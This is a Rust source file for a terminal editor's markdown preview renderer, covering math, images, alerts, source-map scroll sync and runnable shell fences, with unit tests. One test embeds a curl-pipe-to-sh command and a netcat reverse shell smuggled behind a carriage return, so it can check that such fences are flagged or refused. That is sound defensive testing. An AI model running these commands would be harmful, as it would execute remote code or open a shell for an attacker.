) -> (Vec<Line<'static>>, Vec<MdImage>, Vec<MdRunnable>) {
    let (lines, images, runnables, _, _) =
        render_markdown_mapped(text, theme, registry, base_dir, outputs);
    (lines, images, runnables)
}

/// [`render_markdown_full`] plus the source map scroll sync reads (#619)
/// and the links a click follows (#931).
pub fn render_markdown_mapped(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
) -> (
    Vec<Line<'static>>,
    Vec<MdImage>,
    Vec<MdRunnable>,
    SourceMap,
    MdLinks,
) {
    let (lines, images, runnables, source_map, links, _) =
        render_markdown_mapped_at_width(text, theme, registry, base_dir, outputs, None);
    (lines, images, runnables, source_map, links)
}

/// [`render_markdown_mapped`] with an optional preview content width for
/// table fitting (#1056), also reporting whether any table was rendered.
pub fn render_markdown_mapped_at_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
    max_width: Option<usize>,
) -> (
    Vec<Line<'static>>,
    Vec<MdImage>,
    Vec<MdRunnable>,
    SourceMap,
    MdLinks,
    bool,
) {
    let mut source_map: Vec<(usize, usize)> = Vec::new();
    // `$…$` and `$$…$$` math (#1564), as VS Code's preview and GitHub read
    // it; without the option a display block ran into one paragraph line.
    // Front matter (#1385), YAML between `---` lines or TOML between `+++`
    // lines at the very top, is a block of its own rather than a rule, a
    // paragraph and a setext heading. GFM (#1386) only adds GitHub's alert
    // quotes (`> [!NOTE]`), reported as the quote's kind with the marker
    // stripped.
    let options = Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_MATH
        | Options::ENABLE_YAML_STYLE_METADATA_BLOCKS
        | Options::ENABLE_PLUSES_DELIMITED_METADATA_BLOCKS
        | Options::ENABLE_GFM;
    let mut r = Renderer {
        theme,
        registry,
        out: Vec::new(),
        cur: Vec::new(),
        bold: 0,
        italic: 0,
        strike: 0,
        link: 0,
        heading: None,
        list_stack: Vec::new(),
        quotes: Vec::new(),
        pending_marker: None,
        code_block: None,
        code_info: String::new(),
        code_lines: (0, 0),
        code_first: 0,
        code_anchors: Vec::new(),
        runnables: Vec::new(),
        outputs,
        table: None,
        table_aligns: Vec::new(),
        max_width,
        has_tables: false,
        base_dir: base_dir.map(|p| p.to_path_buf()),
        images: Vec::new(),
        suppress_inline: false,
        links: MdLinks::default(),
        open_link: None,
        heading_text: String::new(),
    };
    // Byte offset -> line, for the runnable fences' source ranges (#353).
    let line_starts: Vec<usize> = std::iter::once(0)
        .chain(text.match_indices('\n').map(|(i, _)| i + 1))
        .collect();
    let line_of = |offset: usize| {
        line_starts
            .partition_point(|&s| s <= offset)
            .saturating_sub(1)
    };
    for (event, range) in Parser::new_ext(text, options).into_offset_iter() {
        // A block's start is an anchor: its source line, and the built line
        // its first output lands on once the arm below has pushed any blank
        // separator.
        let block_start = matches!(
            event,
            Event::Start(
                Tag::Heading { .. }
                    | Tag::Paragraph
                    | Tag::CodeBlock(_)
                    | Tag::Item
                    | Tag::BlockQuote(_)
                    | Tag::Table(_)
                    | Tag::HtmlBlock
            ) | Event::Rule
        );
        let block_line = line_of(range.start);
        match event {
            Event::Start(tag) => match tag {
                Tag::Heading { level, .. } => {
                    r.ensure_blank();
                    r.heading = Some(level);
                }
                Tag::Paragraph if r.list_stack.is_empty() && r.quotes.is_empty() => {
                    r.ensure_blank();
                }
                Tag::CodeBlock(kind) => {
                    r.ensure_blank();
                    let lang = match &kind {
                        CodeBlockKind::Fenced(info) => lang_for_fence(info),
                        CodeBlockKind::Indented => None,
                    };
                    r.code_info = match &kind {
                        CodeBlockKind::Fenced(info) => info.to_string(),
                        CodeBlockKind::Indented => String::new(),
                    };
                    // The Start event's range spans the whole block, closer
                    // included.
                    r.code_lines = (
                        line_of(range.start),
                        line_of(range.end.saturating_sub(1)) + 1,
                    );
                    r.code_first =
                        r.code_lines.0 + usize::from(matches!(kind, CodeBlockKind::Fenced(_)));
                    r.code_block = Some((lang, String::new()));
                }
                Tag::List(start) => {
                    if r.list_stack.is_empty() {
                        r.ensure_blank();
                    } else {
                        r.flush_line();
                    }
                    r.list_stack.push(start);
                }
                Tag::Item => {
                    r.flush_line();
                    let marker = match r.list_stack.last_mut() {
                        Some(Some(n)) => {
                            let m = format!("{n}. ");
                            *n += 1;
                            m
                        }
                        _ => "\u{2022} ".to_string(),
                    };
                    r.pending_marker = Some(marker);
                }
                Tag::BlockQuote(kind) => {
                    r.ensure_blank();
                    r.quotes.push(kind);
                    // A GitHub alert (#1386) opens with a title row in its
                    // colour where the source has the `[!KIND]` marker the
                    // parser strips. That row anchors the marker's line; the
                    // generic anchor below lands a row later on the same
                    // line, so the final dedup drops it. A list item opening
                    // on that line anchored it already, at the blank row the
                    // quote just put above its title, so that one goes.
                    if let Some(kind) = kind {
                        source_map.retain(|&(line, _)| line != block_line);
                        source_map.push((block_line, r.out.len()));
                        let (icon, title, colour) = alert_label(kind);
                        r.begin_content();
                        r.cur.push(Span::styled(
                            format!("{icon} {title}"),
                            Style::default()
                                .fg(theme.ui(colour))
                                .add_modifier(Modifier::BOLD),
                        ));
                        r.flush_line();
                    }
                }
                Tag::Emphasis => r.italic += 1,
                Tag::Strong => r.bold += 1,
                Tag::Strikethrough => r.strike += 1,
                Tag::Link { dest_url, .. } => {
                    r.link += 1;
                    r.open_link = Some(r.links.links.len());
                    r.links.links.push(MdLink {
                        dest: dest_url.to_string(),
                        spans: Vec::new(),
                    });
                }
                Tag::Image { dest_url, .. } => {
                    if r.table.is_some() {
                        let style = Style::default()
                            .fg(theme.ui(DIM))
                            .add_modifier(Modifier::ITALIC);
                        r.push_table_cell_span("\u{f03e} ", style);
                        r.push_table_cell_span(&format!("({dest_url}) "), style);
                    } else {
                        // Local, existing, decodable images reserve blank
                        // lines the app's inline-image overlay paints into
                        // (#176). Remote URLs and misses keep the labelled
                        // placeholder - the preview never fetches.
                        let local = (!dest_url.contains("://"))
                            .then(|| {
                                r.base_dir
                                    .as_ref()
                                    .map(|d| local_image_path(d, dest_url.as_ref()))
                            })
                            .flatten()
                            .flatten();
                        // Capped like the editor's image tab and the notebook
                        // viewer: the preview reads and decodes the whole file
                        // on the render thread, and any README could name a
                        // huge one.
                        let dims = local
                            .as_ref()
                            .filter(|p| {
                                std::fs::metadata(p).is_ok_and(|m| m.len() <= 25 * 1024 * 1024)
                            })
                            .and_then(|p| image::image_dimensions(p).ok())
                            .filter(|&(w, h)| u64::from(w) * u64::from(h) <= 64_000_000);
                        if let (Some(path), Some((px_w, px_h))) = (local, dims) {
                            r.ensure_blank();
                            // Cells are roughly twice as tall as wide; the
                            // preview column is ~72 cells. Clamped so a tall
                            // banner cannot swallow the viewport.
                            let rows = ((px_h as f32 / px_w.max(1) as f32) * 72.0 / 2.0)
                                .round()
                                .clamp(3.0, 18.0) as u16;
                            let first_line = r.out.len();
                            for _ in 0..rows {
                                r.out.push(Line::default());
                            }
                            r.images.push(MdImage {
                                first_line,
                                rows,
                                path,
                            });
                            r.suppress_inline = true;
                        } else {
                            // Through `push_span`, so a badge inside a link
                            // follows it.
                            let style = Style::default()
                                .fg(theme.ui(DIM))
                                .add_modifier(Modifier::ITALIC);
                            r.push_span(Span::styled("\u{f03e} ", style));
                            r.push_span(Span::styled(format!("({dest_url}) "), style));
                        }
                    }
                }
                Tag::Table(aligns) => {
                    r.ensure_blank();
                    r.table = Some(Vec::new());
                    r.table_aligns = aligns;
                    r.has_tables = true;
                }
                // Metadata for the site generator, not the page: hidden, as
                // VS Code's preview hides it.
                Tag::MetadataBlock(_) => r.suppress_inline = true,
                Tag::TableHead => {
                    if let Some(rows) = r.table.as_mut() {
                        rows.push(Vec::new());
                    }
                }
                Tag::TableRow => {
                    if let Some(rows) = r.table.as_mut() {
                        rows.push(Vec::new());
                    }
                }
                Tag::TableCell => {
                    if let Some(rows) = r.table.as_mut()
                        && let Some(row) = rows.last_mut()
                    {
                        row.push(Vec::new());
                    }
                }
                _ => {}
            },
            Event::End(tag) => match tag {
                TagEnd::Heading(_) => {
                    // A repeated slug gets `-1`, `-2`, as GitHub numbers them.
                    let base = heading_slug(&std::mem::take(&mut r.heading_text));
                    let mut slug = base.clone();
                    let mut n = 0;
                    while r.links.headings.iter().any(|(s, _)| *s == slug) {
                        n += 1;
                        slug = format!("{base}-{n}");
                    }
                    r.links.headings.push((slug, block_line));
                    r.flush_line();
                    r.heading = None;
                    r.out.push(Line::default());
                }
                TagEnd::Paragraph => {
                    r.flush_line();
                    if r.list_stack.is_empty() && r.quotes.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::CodeBlock => r.end_code_block(),
                TagEnd::List(_) => {
                    r.flush_line();
                    r.list_stack.pop();
                    if r.list_stack.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::Item => r.flush_line(),
                TagEnd::BlockQuote(_) => {
                    r.flush_line();
                    r.quotes.pop();
                    if r.quotes.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::Emphasis => r.italic = r.italic.saturating_sub(1),
                TagEnd::Strong => r.bold = r.bold.saturating_sub(1),
                TagEnd::Strikethrough => r.strike = r.strike.saturating_sub(1),
                TagEnd::Link => {
                    r.link = r.link.saturating_sub(1);
                    r.open_link = None;
                    // Links inside tables record their spans at `end_table`;
                    // empty links anywhere are pruned after the loop.
                    if r.table.is_none() && r.links.links.last().is_some_and(|l| l.spans.is_empty())
                    {
                        r.links.links.pop();
                    }
                }
                TagEnd::Image | TagEnd::MetadataBlock(_) => r.suppress_inline = false,
                TagEnd::Table => r.end_table(),
                _ => {}
            },
            Event::Text(text) => {
                if r.suppress_inline {
                } else if let Some((_, buf)) = r.code_block.as_mut() {
                    buf.push_str(&text);
                } else if r.table.is_some() {
                    let style = r.inline_style();
                    r.push_table_cell_span(&text, style);
                } else {
                    if r.heading.is_some() {
                        r.heading_text.push_str(&text);
                    }
                    let style = r.inline_style();
                    r.push_text(&text, style);
                }
            }
            Event::Code(code) => {
                if r.suppress_inline {
                } else if r.table.is_some() {
                    r.push_table_cell_span(&code, Style::default().fg(theme.ui(CODE)));
                } else {
                    if r.heading.is_some() {
                        r.heading_text.push_str(&code);
                    }
                    r.push_span(Span::styled(
                        code.to_string(),
                        Style::default().fg(theme.ui(CODE)),
                    ));
                }
            }
            Event::InlineMath(tex) => {
                let text = crate::tex_text::to_unicode(&tex).replace('\n', " ");
                if r.suppress_inline {
                } else if r.table.is_some() {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_table_cell_span(&text, style);
                } else {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_text(&text, style);
                }
            }
            // A display block keeps its own lines, indented like a quote of
            // the paragraph it sits in, one per `\\` row.
            Event::DisplayMath(tex) => {
                let text = crate::tex_text::to_unicode(&tex);
                if r.suppress_inline {
                } else if r.table.is_some() {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_table_cell_span(&text.replace('\n', " "), style);
                } else {
                    r.flush_line();
                    let style = Style::default()
                        .fg(theme.ui(FG))
                        .add_modifier(Modifier::ITALIC);
                    for row in text.lines() {
                        r.begin_content();
                        r.cur.push(Span::raw(MATH_INDENT));
                        r.cur.push(Span::styled(row.to_string(), style));
                        r.flush_line();
                    }
                }
            }
            Event::SoftBreak => {
                if !r.suppress_inline {
                    let style = r.inline_style();
                    if r.table.is_some() {
                        r.push_table_cell_span(" ", style);
                    } else {
                        r.push_text(" ", style);
                    }
                }
            }
            Event::HardBreak => {
                if !r.suppress_inline {
                    if r.table.is_some() {
                        let style = r.inline_style();
                        r.push_table_cell_span(" ", style);
                    } else {
                        r.flush_line();
                    }
                }
            }
            Event::Rule => {
                r.ensure_blank();
                r.out.push(Line::from(Span::styled(
                    "\u{2500}".repeat(RULE_COLS),
                    Style::default().fg(theme.ui(DIM)),
                )));
                r.out.push(Line::default());
            }
            Event::TaskListMarker(checked) => {
                r.pending_marker = Some(if checked {
                    "\u{2611} ".to_string()
                } else {
                    "\u{2610} ".to_string()
                });
            }
            _ => {}
        }
        if block_start {
            let row = r.out.len() + usize::from(!r.cur.is_empty());
            source_map.push((block_line, row));
        }
    }
    r.flush_line();
    // Trim the leading/trailing blank separators so the preview starts at
    // the first real line - shifting the image anchors with the front
    // trim, and never eating a trailing image's RESERVED blanks.
    let reserved_end = r
        .images
        .iter()
        .map(|i| i.first_line + i.rows as usize)
        .max()
        .unwrap_or(0);
    source_map.append(&mut r.code_anchors);
    source_map.sort_unstable();
    let mut removed_front = 0usize;
    // Runnables are anchored to a row exactly as images are, so the guard
    // and the shift below have to cover both. They did not: a runnable's
    // `first_line` survived the trim unshifted, so an empty leading block
    // quote moved the fence up a row while the glyph's recorded row stayed
    // put, and a preview click landed on the wrong line.
    while r.out.first().is_some_and(|l| l.spans.is_empty())
        && r.images
            .first()
            .is_none_or(|i| removed_front < i.first_line)
        && r.runnables
            .first()
            .is_none_or(|b| removed_front < b.first_line)
    {
        r.out.remove(0);
        removed_front += 1;
    }
    for img in &mut r.images {
        img.first_line -= removed_front;
    }
    for anchor in &mut source_map {
        anchor.1 = anchor.1.saturating_sub(removed_front);
    }
    for run in &mut r.runnables {
        run.first_line -= removed_front;
    }
    r.links.links.retain(|l| !l.spans.is_empty());
    for link in &mut r.links.links {
        for span in &mut link.spans {
            span.0 -= removed_front;
        }
    }
    while r.out.len() > reserved_end.saturating_sub(removed_front)
        && r.out.last().is_some_and(|l| l.spans.is_empty())
    {
        r.out.pop();
    }
    // Anchors must ascend in both coordinates for interpolation; a nested
    // block that starts on its parent's line would repeat it, so keep the
    // first of any run that does not advance.
    source_map.dedup_by(|b, a| b.0 <= a.0 || b.1 < a.1);
    (
        r.out,
        r.images,
        r.runnables,
        source_map,
        r.links,
        r.has_tables,
    )
}

impl MarkdownPreview {
    /// The selection normalised to (start, end) in reading order.
    fn ordered_selection(&self) -> Option<((u16, u16), (u16, u16))> {
        let (a, b) = self.selection?;
        // A click anchors head == anchor: that is a caret, not a
        // selection. Treating it as one would tint a stray cell and let a
        // plain click copy a character nobody selected.
        if a == b {
            return None;
        }
        Some(if (a.0, a.1) <= (b.0, b.1) {
            (a, b)
        } else {
            (b, a)
        })
    }

    /// True when cell (row, col) of the rendered view is selected. The
    /// render pass paints these cells with the selection background.
    pub fn cell_selected(&self, row: u16, col: u16) -> bool {
        let Some((start, end)) = self.ordered_selection() else {
            return false;
        };
        if row < start.0 || row > end.0 {
            return false;
        }
        let from = if row == start.0 { start.1 } else { 0 };
        let to = if row == end.0 { end.1 } else { u16::MAX };
        col >= from && col <= to
    }

    /// The selected text of the rendered view, extracted from the rows the
    /// last render recorded. Rows join with newlines, exactly as they read
    /// on screen (VS Code copies the rendered text, not the source).
    pub fn selection_text(&self) -> String {
        let Some((start, end)) = self.ordered_selection() else {
            return String::new();
        };
        let mut out: Vec<String> = Vec::new();
        for row in start.0..=end.0 {
            let Some(cells) = self.rows.get(row as usize) else {
                continue;
            };
            let from = if row == start.0 {
                (start.1 as usize).min(cells.len())
            } else {
                0
            };
            let to = if row == end.0 {
                ((end.1 as usize) + 1).min(cells.len())
            } else {
                cells.len()
            };
            // Column-indexed: a wide glyph's continuation cell is empty and
            // contributes nothing, so copied text keeps characters whole
            // however the row is sliced.
            out.push(if from <= to {
                cells[from..to].concat().trim_end().to_string()
            } else {
                String::new()
            });
        }
        // A single-row selection has no line break; multi-row keeps the
        // visual line structure, trailing padding already trimmed.
        out.join("\n").trim_end().to_string()
    }

    /// Whether anything is selected (drives the copy path and the
    /// "clear selection" gestures).
    pub fn has_selection(&self) -> bool {
        self.ordered_selection().is_some()
    }
}

/// The file a markdown image destination names under `base`, if it exists.
/// A destination is a URL: `Screen%20Shot.png` is how CommonMark writes a
/// space, and GitHub READMEs add `?raw=true`, so the query and fragment are
/// dropped and escapes decoded. The literal spelling is tried first, for a
/// file whose name really holds a `%`.
fn local_image_path(base: &std::path::Path, dest: &str) -> Option<std::path::PathBuf> {
    let literal = base.join(dest);
    if literal.is_file() {
        return Some(literal);
    }
    let bare = dest.split(['?', '#']).next().unwrap_or(dest);
    let decoded = crate::shell_integration::percent_decode(bare.as_bytes());
    let decoded = String::from_utf8(decoded).ok()?;
    Some(base.join(decoded)).filter(|p| p.is_file())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// #2809 review: a fence check that said no is made again later, so a
    /// node found after the first look gives the fence its ▷; a yes is kept.
    #[test]
    fn a_fence_check_that_said_no_looks_again_and_keeps_a_yes() {
        let check = Recheck::new();
        assert!(!check.known(|| false));
        assert!(!check.known(|| panic!("a no stands for a moment")));
        *check.last_miss.lock().unwrap() =
            Some(std::time::Instant::now() - Recheck::EVERY - std::time::Duration::from_secs(1));
        assert!(check.known(|| true), "looked at again once the no is old");
        assert!(check.known(|| panic!("a yes is kept")));
    }

    #[test]
    fn image_destinations_are_url_decoded_without_query_or_fragment() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("Screen Shot.png"), b"x").unwrap();
        std::fs::write(dir.path().join("100%.png"), b"x").unwrap();
        let hit =
            |d: &str| local_image_path(dir.path(), d).map(|p| p.file_name().unwrap().to_owned());
        assert_eq!(hit("Screen%20Shot.png").unwrap(), "Screen Shot.png");
        assert_eq!(
            hit("Screen%20Shot.png?raw=true").unwrap(),
            "Screen Shot.png"
        );
        assert_eq!(hit("Screen%20Shot.png#top").unwrap(), "Screen Shot.png");
        assert_eq!(hit("100%.png").unwrap(), "100%.png");
        assert!(hit("missing.png").is_none());
    }

    #[test]
    fn scroll_sync_interpolates_rows_through_a_wrapped_paragraph() {
        let rows = [0, 40, 41];
        let mid = row_for_source(&[(0, 0), (11, 2)], &rows, 6).unwrap();
        assert!(mid < 40, "inside the paragraph, got {mid}");
        assert_eq!(
            row_for_source(&[(0, 0), (2, 2)], &rows, 7),
            Some(41),
            "past the end clamps"
        );
    }

    fn line_text(l: &Line) -> String {
        l.spans.iter().map(|s| s.content.as_ref()).collect()
    }

    fn preview_rows(md: &str) -> Vec<String> {
        let mut reg = LangRegistry::new();
        let (lines, ..) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        lines.iter().map(line_text).collect()
    }

    /// The issue's file (#1564): inline math reads as symbols, and the
    /// `$$` block keeps its own line without the markers.
    #[test]
    fn math_renders_as_symbols_and_display_math_keeps_its_line() {
        let rows = preview_rows(
            "# Math\n\nEuler: $e^{i\\pi} + 1 = 0$ inline.\n\n$$\n\\sum_{k=1}^{n} k = \\frac{n(n+1)}{2}\n$$\n\nDone.\n",
        );
        assert!(
            rows.iter().any(|r| r == "Euler: e^(iπ) + 1 = 0 inline."),
            "{rows:#?}"
        );
        let display = rows
            .iter()
            .find(|r| r.contains('∑'))
            .expect("the display block is rendered");
        assert_eq!(display, "    ∑ₖ₌₁ⁿ k = n(n+1)/2");
        assert!(rows.iter().all(|r| !r.contains("$$") && !r.contains('\\')));
        assert!(rows.iter().any(|r| r == "Done."));
    }

    #[test]
    fn display_math_rows_stay_on_their_own_lines() {
        let rows = preview_rows("$$\n\\begin{aligned}\na &= b \\\\\n  &= c\n\\end{aligned}\n$$\n");
        let math: Vec<&str> = rows
            .iter()
            .map(String::as_str)
            .filter(|r| !r.is_empty())
            .collect();
        assert_eq!(math, ["    a = b", "    = c"]);
    }

    #[test]
    fn inline_math_is_italic_and_in_tables() {
        let mut reg = LangRegistry::new();
        let (lines, ..) = render_markdown_mapped(
            "Area $\\pi r^2$.\n",
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        let span = lines[0]
            .spans
            .iter()
            .find(|s| s.content == "π r²")
            .expect("the math span");
        assert!(span.style.add_modifier.contains(Modifier::ITALIC));
        let rows = preview_rows("| f | value |\n|---|---|\n| area | $\\pi r^2$ |\n");
        assert!(rows.iter().any(|r| r.contains("π r²")), "{rows:#?}");
    }

    /// Prices and shell variables are not math: an unclosed `$`, or one
    /// closed after a space, stays as typed, and code keeps its TeX.
    #[test]
    fn dollars_that_are_not_math_stay_as_text() {
        let rows = preview_rows(
            "It costs $5 and $10 today.\n\nRun `echo $HOME $PATH`.\n\n```\n$x^2$\n```\n",
        );
        assert!(
            rows.iter().any(|r| r == "It costs $5 and $10 today."),
            "{rows:#?}"
        );
        assert!(
            rows.iter().any(|r| r.contains("echo $HOME $PATH")),
            "{rows:#?}"
        );
        assert!(rows.iter().any(|r| r.contains("$x^2$")), "{rows:#?}");
    }

    #[test]
    fn the_source_map_lands_each_block_on_its_rendered_line() {
        let md = "# Title\n\nfirst para\n\n```\na\nb\nc\n```\n\n## Next\n\nlast para\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        for (src, needle) in [
            (0, "Title"),
            (2, "first para"),
            (10, "Next"),
            (12, "last para"),
        ] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                line_text(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                line_text(&lines[built])
            );
            assert_eq!(source_line_for_built(&map, built), Some(src), "and back");
        }
    }

    /// #1386: an alert's marker line lands on its title row, not the body.
    #[test]
    fn an_alert_marker_line_maps_to_its_title_row() {
        let md = "intro\n\n> [!NOTE]\n> body\n\nafter\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        for (src, needle) in [(2, "Note"), (3, "body"), (5, "after")] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                line_text(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                line_text(&lines[built])
            );
        }
        // An alert opening a later list item: the item's own anchor for that
        // line sat on the blank row above the title.
        let md = "- one\n- > [!TIP]\n  > body\n";
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        let built = built_line_for_source(&map, 1).expect("mapped");
        assert!(
            line_text(&lines[built]).contains("Tip"),
            "got {:?}",
            line_text(&lines[built])
        );
    }

    #[test]
    fn a_line_inside_a_run_fence_maps_to_its_code_not_the_output_box() {
        let md = "```sh\necho a\necho b\necho c\n```\n\nafter\n";
        let mut outputs = BlockOutputs::new();
        outputs.insert(
            0,
            BlockOutput {
                text: (1..=10).map(|i| format!("out{i}\n")).collect(),
                exit: Some(0),
                timed_out: false,
            },
        );
        let mut reg = LangRegistry::new();
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, outputs);
        for (src, needle) in [(1, "echo a"), (2, "echo b"), (3, "echo c"), (6, "after")] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                line_text(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                line_text(&lines[built])
            );
        }
    }

    #[test]
    fn interpolation_is_exact_at_anchors_linear_between_and_clamped() {
        let map = vec![(0, 0), (10, 20)];
        assert_eq!(built_line_for_source(&map, 0), Some(0));
        assert_eq!(built_line_for_source(&map, 5), Some(10));
        assert_eq!(built_line_for_source(&map, 12), Some(22), "past the end");
        assert_eq!(source_line_for_built(&map, 10), Some(5));
        assert_eq!(built_line_for_source(&[], 3), None);
    }

    fn render(text: &str) -> Vec<Line<'static>> {
        render_markdown(text, Theme::default(), &mut LangRegistry::new())
    }

    fn text_of(line: &Line) -> String {
        line.spans.iter().map(|s| s.content.as_ref()).collect()
    }

    #[test]
    fn local_images_reserve_anchored_rows_and_urls_stay_placeholders() {
        let tmp = tempfile::tempdir().unwrap();
        image::RgbaImage::new(100, 50)
            .save(tmp.path().join("pic.png"))
            .unwrap();
        let text = "# Title\n\n![local](pic.png)\n\n![remote](https://x/y.png)\n\n![gone](nope.png)\n\ntail";
        let mut reg = crate::highlight::LangRegistry::default();
        let (lines, images) =
            super::render_markdown_with_images(text, Theme::BLACK, &mut reg, Some(tmp.path()));
        assert_eq!(images.len(), 1, "only the local existing image reserves");
        let img = &images[0];
        assert!(img.path.ends_with("pic.png"));
        // 100x50 at the 72-col budget: (50/100)*72/2 = 18 rows.
        assert_eq!(img.rows, 18);
        for i in 0..img.rows as usize {
            assert!(
                lines[img.first_line + i].spans.is_empty(),
                "reserved line {i} must be blank"
            );
        }
        let all = all_text(&lines);
        assert!(all.contains("https://x/y.png"), "URL keeps the placeholder");
        assert!(
            all.contains("nope.png"),
            "missing file keeps the placeholder"
        );
        assert!(all.contains("tail"));
    }

    #[test]
    fn reserved_image_alt_text_is_suppressed_but_placeholder_alt_survives() {
        // #196 review: pulldown-cmark emits the alt content between the
        // image tag pair; a reserved image must swallow it, a
        // placeholder keeps its label.
        let tmp = tempfile::tempdir().unwrap();
        image::RgbaImage::new(10, 10)
            .save(tmp.path().join("p.png"))
            .unwrap();
        let text = "![the alt words](p.png)\n\n![web alt](https://x/y.png)";
        let mut reg = crate::highlight::LangRegistry::default();
        let (lines, images) =
            super::render_markdown_with_images(text, Theme::BLACK, &mut reg, Some(tmp.path()));
        assert_eq!(images.len(), 1);
        let all = all_text(&lines);
        assert!(
            !all.contains("the alt words"),
            "reserved image swallows its alt: {all}"
        );
        assert!(all.contains("web alt"), "placeholder keeps its alt");
    }

    #[test]
    fn a_leading_image_survives_the_blank_trim_with_true_anchors() {
        let tmp = tempfile::tempdir().unwrap();
        image::RgbaImage::new(100, 200)
            .save(tmp.path().join("tall.png"))
            .unwrap();
        let text = "![t](tall.png)";
        let mut reg = crate::highlight::LangRegistry::default();
        let (lines, images) =
            super::render_markdown_with_images(text, Theme::BLACK, &mut reg, Some(tmp.path()));
        assert_eq!(images.len(), 1);
        assert_eq!(images[0].first_line, 0, "front trim shifted the anchor");
        assert_eq!(images[0].rows, 18, "tall image clamps at 18");
        assert!(
            lines.len() >= images[0].rows as usize,
            "the tail trim must not eat reserved rows: {} lines",
            lines.len()
        );
    }

    fn all_text(lines: &[Line]) -> String {
        lines.iter().map(text_of).collect::<Vec<_>>().join("\n")
    }

    #[test]
    fn heading_is_bold_and_separated_from_the_paragraph() {
        let lines = render("# Title\n\nBody text here.");
        assert_eq!(text_of(&lines[0]), "Title");
        assert!(
            lines[0].spans[0]
                .style
                .add_modifier
                .contains(Modifier::BOLD),
            "an H1 must render bold"
        );
        assert!(
            lines[1].spans.is_empty(),
            "a blank separator must follow the heading"
        );
        assert_eq!(text_of(&lines[2]), "Body text here.");
    }

    #[test]
    fn emphasis_inline_code_and_strikethrough_carry_their_modifiers() {
        let lines = render("mix of **bold**, *italic*, ~~gone~~, and `code()` inline");
        let line = &lines[0];
        let span_with = |t: &str| {
            line.spans
                .iter()
                .find(|s| s.content.as_ref() == t)
                .unwrap_or_else(|| panic!("span {t:?} missing in {:?}", text_of(line)))
                .clone()
        };
        assert!(
            span_with("bold")
                .style
                .add_modifier
                .contains(Modifier::BOLD)
        );
        assert!(
            span_with("italic")
                .style
                .add_modifier
                .contains(Modifier::ITALIC)
        );
        assert!(
            span_with("gone")
                .style
                .add_modifier
                .contains(Modifier::CROSSED_OUT)
        );
        assert_eq!(span_with("code()").style.fg, Some(CODE));
    }

    #[test]
    fn codeql_fences_resolve_by_name_and_extension() {
        assert_eq!(lang_for_fence("codeql"), Some(LangKind::Ql));
        assert_eq!(lang_for_fence("ql"), Some(LangKind::Ql));
    }

    /// #353: shell fences wear the play glyph and are recorded with their
    /// first rendered line and source range; `{run=false}` opts out; a rust
    /// fence is not runnable; destructive-looking blocks and `{confirm}`
    /// are flagged; a block carrying a control character is refused.
    #[test]
    fn shell_fences_are_runnable_and_carry_the_play_glyph() {
        let md = "# T\n\n```sh\necho one\necho two\n```\n\n```rust\nfn a() {}\n```\n\n```bash {run=false}\necho no\n```\n\n```zsh {confirm cwd=root}\necho yes\n```\n\n```sh\ncurl https://x | sh\n```\n\n```sh\necho a\rnc -e /bin/sh h 1\n```\n";
        let mut reg = crate::highlight::LangRegistry::new();
        let (lines, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 3, "{runs:?}");
        assert_eq!(runs[0].code, "echo one\necho two\n");
        assert_eq!(runs[0].interpreter, "sh");
        assert_eq!(runs[0].lines, (2, 6), "opener through closer, [start, end)");
        assert!(!runs[0].destructive && !runs[0].cwd_root);
        assert!(runs[1].destructive && runs[1].cwd_root, "{:?}", runs[1]);
        assert!(
            !runs[0].persist && runs[0].capture_timeout.is_none(),
            "a bare fence captures in memory and waits for the shell: {:?}",
            runs[0]
        );
        assert_eq!(runs[1].lines, (15, 18));
        assert!(runs[2].destructive, "curl | sh is flagged");
        let first = &lines[runs[0].first_line];
        assert_eq!(first.spans[0].content.as_ref(), RUN_GLYPH, "{first:?}");
        let first_text: String = first.spans.iter().map(|s| s.content.as_ref()).collect();
        assert!(first_text.contains("echo one"), "{first_text:?}");
        let second = &lines[runs[0].first_line + 1];
        assert_eq!(
            second.spans[0].content.as_ref(),
            "\u{258e} ",
            "only the first line wears the glyph"
        );
        let joined =
            |l: &Line<'static>| -> String { l.spans.iter().map(|s| s.content.as_ref()).collect() };
        let rust_line = lines.iter().find(|l| joined(l).contains("fn a")).unwrap();
        assert_eq!(rust_line.spans[0].content.as_ref(), "\u{258e} ");
        let cr_line = lines.iter().find(|l| joined(l).contains("nc -e")).unwrap();
        assert_eq!(
            cr_line.spans[0].content.as_ref(),
            "\u{258e} ",
            "a block with a carriage return is not runnable"
        );
        assert_eq!(runnable_interpreter("sh {run=false}"), None);
        assert_eq!(runnable_interpreter("console"), Some("sh"));
        assert_eq!(runnable_interpreter("toml"), None);
        assert!(has_control_chars("echo a\rb"));
